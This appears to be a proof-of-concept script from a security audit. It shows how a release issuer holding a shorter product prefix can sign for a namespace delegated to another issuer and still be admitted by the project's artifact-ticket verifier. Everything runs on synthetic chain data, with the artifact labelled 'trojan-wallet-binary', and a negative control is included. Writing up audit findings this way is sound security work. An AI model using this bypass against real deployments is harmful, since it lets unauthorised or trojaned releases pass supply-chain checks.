#!/usr/bin/env python3
"""
PoC 01 — Class I (HIGH / BLOCKER): Gatekeeper Longest-Prefix Release Issuer Hijack (F-01 / H4-04)

Spec Citation:
  - profiles/PROFILE-artifact-v1.md:31 — `trusted_release_issuers[]` governs `product_id`
    namespaces via "deterministic longest-prefix matching across configured issuers".
Code Citation:
  - tools/seallink_verifier.py:12683-12699 — `verify_artifact_ticket` filters
    `trusted_release_issuers` by `if not _same_actor_reg(rel_p["issuer"], tr["issuer_pin"]): continue`
    BEFORE computing the longest matching prefix!

Exploit:
  - Policy configures two release issuers:
      Issuer A ("id/org-root"):    product_id_prefixes = ["org.example/"]
      Issuer B ("id/org-wallet"):  product_id_prefixes = ["org.example/critical/"]
  - Issuer A signs a release for "org.example/critical/wallet" (which MUST belong exclusively
    to Issuer B under longest-prefix matching across configured issuers).
  - Unmodified `Tier1Verifier.verify_artifact_ticket` (strict Draft 2020-12 JSON Schema validation
    enabled) ADMITS Issuer A's hijack release!

Negative Control:
  - Issuer A signing an unmatched namespace "other.example/wallet" is properly REFUSED
    with `ARTIFACT_POLICY_DENIED`.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc01:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc01:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(genesis: str, tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": genesis,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_in(ch: dict[str, Any]) -> dict[str, Any]:
    fk = ch["_fund_k"]
    return sv.make_segwit_input(
        ch["_fund_txid"], 0, sighash=0x01, witness_extra=[fk["pk33"]], prevout_script_pubkey_hex=fk["p2wpkh_spk"]
    )


def _add_tx(ch: dict[str, Any], txid: str, h: int, opreturn_hex: str) -> None:
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": [_w_in(ch)],
        "outputs": {"0": {"script_pubkey_hex": opreturn_hex, "value_sat": 0}},
    }


def _add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any]) -> None:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=748000, update_height=749000)
    for u in rec["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = _bh(uh)
        u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec


def _sign_bip340(payload: dict[str, Any], sk: bytes, xonly: str) -> dict[str, Any]:
    pol = {"m": 1, "pks": [xonly]}
    sig = sl.schnorr_sign(sl.signing_digest(payload), sk, b"\x00" * 32)
    return {"payload": payload, "signatures": {"policy": pol, "sigs": [{"pk": xonly, "sig": sig}]}}


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    genesis = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=genesis,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )
    ch = _make_chain(genesis)

    # Actors:
    # - Notary N1 (trusted notary for required claim "build-reproducible")
    # - Issuer A ("id/org-root"):    owns broad prefix "org.example/"
    # - Issuer B ("id/org-wallet"):  owns specific prefix "org.example/critical/"
    kn_o, kn_role = _kp("notary-owner"), _kp("notary-role")
    ka_o, ka_role = _kp("issuerA-owner"), _kp("issuerA-role")
    kb_o, kb_role = _kp("issuerB-owner"), _kp("issuerB-role")

    reg_n = {"txid": _h32("reg-notary"), "vout": 0}
    reg_a = {"txid": _h32("reg-issuerA"), "vout": 0}
    reg_b = {"txid": _h32("reg-issuerB"), "vout": 0}

    _add_name(ch, "id/notary1", reg_n, kn_o["owner_pol"], {"link": {"notary": kn_role["xonly"]}})
    _add_name(ch, "id/org-root", reg_a, ka_o["owner_pol"], {"link": {"release": ka_role["xonly"]}})
    _add_name(ch, "id/org-wallet", reg_b, kb_o["owner_pol"], {"link": {"release": kb_role["xonly"]}})

    art_id = {"digest": _h32("trojan-wallet-binary"), "scheme": "sha256"}
    target_id = sl.artifact_target_id(art_id)

    # Notary N1 signs an eternal artifact-notarization (anchored via 0x04)
    notary_payload = {
        "act_kind": "artifact-notarization",
        "attested_at": 1769990000,
        "details": {
            "artifact_identity": art_id,
            "claims": [{"claim_id": "seallink/build-reproducible", "verdict": "pass"}],
            "kind": "artifact-notarization",
        },
        "genesis": genesis,
        "lifecycle": "eternal",
        "network": "main",
        "notary": {
            "name": "id/notary1",
            "owner_policy": kn_o["owner_pol"],
            "registration": reg_n,
            "role_policy": {"m": 1, "pks": [kn_role["xonly"]]},
        },
        "target_sha256": target_id,
        "tip_hash": _bh(749499),
        "tip_height": 749499,
        "type": "seallink-notary/1",
    }
    notary_env = _sign_bip340(notary_payload, kn_role["sk"], kn_role["xonly"])
    notary_txid = _h32("notary-anchor-0x04")
    _add_tx(ch, notary_txid, 749500, sl.encode_opreturn(0x04, sl.content_addr(notary_env)).hex())

    # GatekeeperPolicy delegates "org.example/critical/" specifically to Issuer B ("id/org-wallet"),
    # while Issuer A ("id/org-root") only holds the shorter fallback prefix "org.example/".
    policy = {
        "allow_reinstatement": True,
        "mode": "hardened",
        "quorum_m": 1,
        "require_release": True,
        "required_claims": ["seallink/build-reproducible"],
        "trusted_notaries": [
            {"notary_pin": {"name": "id/notary1", "registration": reg_n}},
        ],
        "trusted_release_issuers": [
            {
                "allowed_product_prefixes": ["org.example/"],
                "issuer_pin": {"name": "id/org-root", "registration": reg_a},
            },
            {
                "allowed_product_prefixes": ["org.example/critical/"],
                "issuer_pin": {"name": "id/org-wallet", "registration": reg_b},
            },
        ],
    }

    def _build_ticket(product_id: str, label: str) -> dict[str, Any]:
        rel_payload = {
            "artifact_identity": art_id,
            "genesis": genesis,
            "issuer": {
                "name": "id/org-root",
                "owner_policy": ka_o["owner_pol"],
                "registration": reg_a,
                "role_policy": {"m": 1, "pks": [ka_role["xonly"]]},
            },
            "lifecycle": "eternal",
            "network": "main",
            "product_id": product_id,
            "release_seq": 1,
            "released_at": 1769990000,
            "target_sha256": target_id,
            "type": "seallink-release/1",
            "version_str": "1.0.0",
        }
        rel_env = _sign_bip340(rel_payload, ka_role["sk"], ka_role["xonly"])
        rel_txid = _h32(f"rel-anchor-{label}")
        _add_tx(ch, rel_txid, 749600, sl.encode_opreturn(0x09, sl.content_addr(rel_env)).hex())
        return {
            "artifact_identity": art_id,
            "genesis": genesis,
            "network": "main",
            "notarizations": [{"anchor_txid": notary_txid, "notary_act": notary_env}],
            "release": rel_env,
            "release_anchor_txid": rel_txid,
            "target_sha256": target_id,
            "type": "seallink-ticket/1",
        }

    # POSITIVE EXPLOIT:
    # Shorter-prefix Issuer A ("org.example/") hijacks "org.example/critical/wallet",
    # which under longest-prefix matching across configured issuers belongs strictly to Issuer B!
    hijack_ticket = _build_ticket("org.example/critical/wallet", "hijack")
    res_exploit = v.verify_artifact_ticket(hijack_ticket, policy, _clean_ch(ch))
    assert res_exploit.verdict == "ADMIT", f"Expected hijack to ADMIT on vulnerable draft.22, got {res_exploit}"

    # NEGATIVE CONTROL:
    # Issuer A signing a product_id outside its own prefixes ("other.example/wallet") is refused.
    control_ticket = _build_ticket("other.example/wallet", "control")
    res_ctrl = v.verify_artifact_ticket(control_ticket, policy, _clean_ch(ch))
    assert res_ctrl.verdict == "REFUSE" and res_ctrl.refusal_code == "ARTIFACT_POLICY_DENIED", (
        f"Expected negative control REFUSE/ARTIFACT_POLICY_DENIED, got {res_ctrl}"
    )

    print("[PASS] PoC 01 (F-01 / H4-04): CONFIRMED Class I exploit — shorter-prefix Issuer A ('org.example/')")
    print("       ADMITTED for 'org.example/critical/wallet' despite Issuer B owning 'org.example/critical/'")
    print(f"       Exploit verdict: {res_exploit.verdict} | Negative control verdict: {res_ctrl.verdict}/{res_ctrl.refusal_code}")


if __name__ == "__main__":
    main()
